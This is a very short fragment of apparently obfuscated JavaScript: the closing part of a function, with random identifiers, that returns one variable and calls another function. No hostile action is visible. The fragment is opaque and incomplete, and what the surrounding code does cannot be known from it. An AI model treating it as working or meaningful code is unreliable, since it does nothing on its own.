=function(){return QRDjnNHZyExj;};return b$uDmFSLXmIK$qucbTlpj();}
